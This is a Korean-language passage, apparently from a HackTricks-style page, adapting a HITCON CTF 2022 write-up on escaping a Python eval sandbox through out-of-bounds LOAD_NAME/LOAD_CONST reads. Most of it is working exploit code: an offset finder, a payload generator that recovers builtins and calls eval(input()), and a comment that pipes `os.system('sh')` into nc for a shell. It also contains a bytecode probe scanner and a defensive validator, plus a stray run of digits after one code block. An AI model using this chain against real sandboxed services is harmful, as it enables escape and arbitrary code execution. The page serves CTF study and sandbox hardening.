# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>LOAD_NAME / LOAD_CONST opcode 범위 초과 읽기

{{#include ../../../banners/hacktricks-training.md}}

이 페이지는 Splitline의 HITCON CTF 2022 "V O I D" 원본 풀이와 익스플로잇 체인을 각색했습니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>요약 <a href="#tldr-2" id="tldr-2"></a>

`LOAD_NAME` 또는 `LOAD_CONST` 피연산자는 의도적으로 짧게 만든 `co_names` 또는 `co_consts` 튜플의 범위 밖을 읽을 수 있습니다. 이 문제에서는 근처 항목에 `__getattribute__` 같은 유용한 속성이 들어 있을 때까지 도달 불가능한 더미 이름을 사용합니다.<sup>[[1]](#references)</sup>

나머지 페이로드는 복구한 이름을 재사용해 샌드박스를 탈출합니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>개요 <a href="#overview-1" id="overview-1"></a>

문제의 래퍼는 짧으며, 평가 전에 표현식 하나를 컴파일합니다.<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

입력은 Python 코드 객체로 컴파일된 다음, 래퍼가 `co_consts`와 `co_names`를 빈 튜플로 바꾸고 `eval`을 호출합니다.<sup>[[1]](#references)[[5]](#references)</sup>

생성된 명령어가 이 테이블 중 하나를 계속 인덱싱하면 인터프리터가 충돌하거나, 빌드에 따라 인접 객체의 포인터가 노출될 수 있습니다.<sup>[[1]](#references)</sup>

### 범위 초과 읽기 <a href="#out-of-bound-read" id="out-of-bound-read"></a>

세그멘테이션 오류는 어떻게 발생할까요?

`[a, b, c]`와 같은 리스트 표현식의 경우, 컴파일러는 피연산자가 연속된 `LOAD_NAME` 명령어를 생성합니다.<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

`co_names`를 `()`로 바꿔도 바이트코드에는 여전히 `LOAD_NAME 2`가 남습니다. 따라서 검사되지 않은 튜플 접근은 `IndexError`를 발생시키는 대신 튜플 범위 밖의 포인터를 가져올 수 있습니다.<sup>[[1]](#references)[[3]](#references)</sup>

여기서 핵심 원시 기능은 `LOAD_NAME`과 `LOAD_CONST`입니다. 각각의 정수 피연산자는 `co_names`와 `co_consts`의 항목을 선택합니다.<sup>[[1]](#references)[[2]](#references)</sup>

CPython의 디스패치에서 `LOAD_CONST`는 선택된 튜플 항목을 가져와 스택에 넣습니다. 릴리스 빌드에서는 검사되지 않는 튜플 접근자를 사용합니다.<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

대상 인터프리터에서 `LOAD_NAME` 피연산자를 늘려 가며 유용한 항목을 찾으세요. Splitline은 문제 환경에서 700을 넘는 오프셋에서 유용한 항목을 관찰했지만, 메모리 배치는 빌드마다 다릅니다. 주변 메모리를 살펴볼 때는 디버거가 도움이 됩니다.<sup>[[1]](#references)</sup>

### 익스플로잇 생성 <a href="#generating-the-exploit" id="generating-the-exploit"></a>

오프셋에서 유용한 이름을 얻으면, 도달 불가능한 표현식에 범위 밖 조회를 배치하고 도달 가능한 속성 접근에서 같은 `co_names` 슬롯을 참조합니다.<sup>[[1]](#references)</sup>

예를 들어 오프셋 5에서 `__getattribute__`를 얻었다면, 거짓 분기에서 유용한 조회를 수행하면서 해당 이름을 슬롯 5에 유지합니다.<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> 복구되는 텍스트가 반드시 `__getattribute__`일 필요는 없습니다. 페이로드에 쓸 수 있는 식별자라면 무엇이든 해당 슬롯에 넣을 수 있습니다.<sup>[[1]](#references)</sup>

디스어셈블 결과에서 볼 수 있듯이, 컴파일러는 같은 이름이 반복해서 등장하면 `co_names` 슬롯을 재사용합니다.<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

`LOAD_ATTR`도 `co_names`를 통해 이름을 확인하므로, 도달 가능한 분기에서 해당 슬롯을 재사용할 수 있습니다. 최신 CPython 버전의 패킹된 피연산자는 아래 버전 참고 사항에 설명되어 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

상수 없이 불리언 표현식으로 작은 음이 아닌 정수를 만들 수 있습니다.<sup>[[1]](#references)</sup>

- 0: 아니요 \[\[]]
- 1: 아님 \[]
- 2: (아님 \[]) + (아님 \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>익스플로잇 스크립트 <a href="#exploit-script-1" id="exploit-script-1"></a>

원래 익스플로잇은 챌린지의 길이 제한을 지키기 위해 상수 대신 이름을 사용했습니다.<sup>[[1]](#references)</sup>

이 헬퍼는 빈 `co_names` 튜플로 코드 객체를 구성해 후보 이름 오프셋을 검색합니다.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

아래 생성기는 복구한 오프셋을 이름에 대응시켜 소스 수준 페이로드를 출력합니다.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

큰 틀에서 생성된 페이로드는 함수의 전역 변수에 접근하고, `builtins`를 복구한 뒤 `eval(input())`을 호출합니다.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>버전 관련 참고 사항 및 영향받는 opcode(Python 3.11–3.13)

- CPython 3.11–3.13에서도 명령어는 정수 피연산자를 사용해 코드 객체의 상수 테이블과 이름 테이블을 인덱싱합니다. 참조된 인덱스보다 튜플 중 하나라도 짧으면 검사되지 않은 접근으로 인접한 객체 포인터를 읽어 충돌을 일으키거나 해당 포인터가 가리키는 객체에서 작업할 수 있습니다. 정확한 동작은 인터프리터 빌드에 따라 달라집니다.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti`와 (3.12+) `RETURN_CONST consti`는 `co_consts[consti]`를 읽습니다.<sup>[[2]](#references)</sup>
  - 이름 테이블을 직접 사용하는 항목에는 `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, 및 (3.12+) `LOAD_FROM_DICT_OR_GLOBALS`가 있습니다.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` 및 `LOAD_ATTR namei`는 `co_names[namei >> 1]`를 사용합니다. 하위 비트는 문서화된 NULL/메서드 동작을 제어합니다. (3.12+) `LOAD_SUPER_ATTR namei`는 `co_names[namei >> 2]`를 사용하며, 하위 비트에 두 개의 플래그를 넣습니다.<sup>[[2]](#references)</sup>
- Python 3.11부터 도입된 적응형/인라인 캐시는 명령어 사이에 숨겨진 `CACHE` 항목을 추가합니다. 수작업으로 바이트코드를 만들 때는 `co_code`를 구성하는 과정에서 이 항목들을 고려해야 합니다.<sup>[[2]](#references)</sup>

실제로는 바이트코드 레이아웃과 복구한 오프셋이 릴리스 및 빌드마다 다릅니다. 이 기법과 생성된 페이로드를 사용하기 전에 대상 CPython 버전에서 테스트하세요.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>유용한 OOB 인덱스를 찾는 간편 스캐너(3.11+/3.12+ 호환)

고수준 소스가 아니라 바이트코드에서 직접 흥미로운 객체를 탐색하려면, 최소한의 코드 객체를 생성하고 인덱스를 무차별 대입해 볼 수 있습니다. 아래 헬퍼는 대상 인터프리터의 `dis` 메타데이터에 따라 인라인 캐시를 삽입합니다.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

참고
- 대신 이름을 탐색하려면 `LOAD_CONST`를 `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR`로 바꾸고, 대상 opcode에 맞춰 스택 사용 방식과 패킹된 피연산자를 조정하세요.<sup>[[2]](#references)</sup>
- 필요하면 `EXTENDED_ARG` 또는 `arg`의 여러 바이트를 사용해 255보다 큰 인덱스에 접근하세요. 이 헬퍼는 피연산자의 하위 바이트만 출력하므로, 더 큰 인덱스에는 원시 바이트를 직접 구성하거나 여러 번 로드해야 합니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>최소 바이트코드 전용 RCE 패턴(co_consts OOB → builtins → eval/input)

내장 함수 모듈로 해석되는 `co_consts` 인덱스를 찾으면, 스택을 조작해 `co_names` 없이 `eval(input())`을 재구성할 수 있습니다. 공식 B01lers CTF 2024 `awpcode` 자료에도 이와 동일한 OOB 읽기 패턴이 설명되어 있습니다.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

이 스택 전용 접근 방식은 챌린지에서 `co_code`를 직접 제어할 수 있지만 `co_consts=()`와 `co_names=()`를 강제하는 경우 유용합니다. 소스 수준의 트릭을 피하면서 바이트코드 스택 연산과 튜플 빌더를 사용해 페이로드를 작게 유지할 수 있습니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>샌드박스를 위한 방어 검사 및 완화책

신뢰할 수 없는 코드를 컴파일하거나 평가하는 Python 샌드박스를 작성한다면, 바이트코드에서 사용되는 튜플 인덱스의 범위를 CPython이 검사해 줄 것이라고 믿지 마세요. 실행 전에 코드 객체를 검증하세요.<sup>[[2]](#references)[[3]](#references)</sup>

실용적인 검증기(co_consts/co_names에 대한 범위 초과 접근을 거부).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

추가 완화 방안
- 신뢰할 수 없는 입력에 임의의 `CodeType.replace(...)`를 허용하지 않거나, 그 결과로 생성된 코드 객체에 엄격한 구조 검사를 적용하세요.
- CPython의 동작에 의존하는 대신, 신뢰할 수 없는 코드를 OS 수준의 샌드박싱(seccomp, 작업 객체, 컨테이너)을 적용한 별도 프로세스에서 실행하는 방안을 고려하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Splitline의 HITCON CTF 2022 풀이 글 "V O I D"(이 기법의 기원과 전체적인 익스플로잇 흐름)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Python 3.13 `dis` 문서(바이트코드 인덱스, 패킹된 이름 피연산자 및 인라인 캐시)](https://docs.python.org/3.13/library/dis.html)
- [3] [CPython 3.13.5 튜플 접근 매크로(`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [B01lers CTF 2024 `awpcode` 챌린지 풀이 글(CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python C API: 코드 객체](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
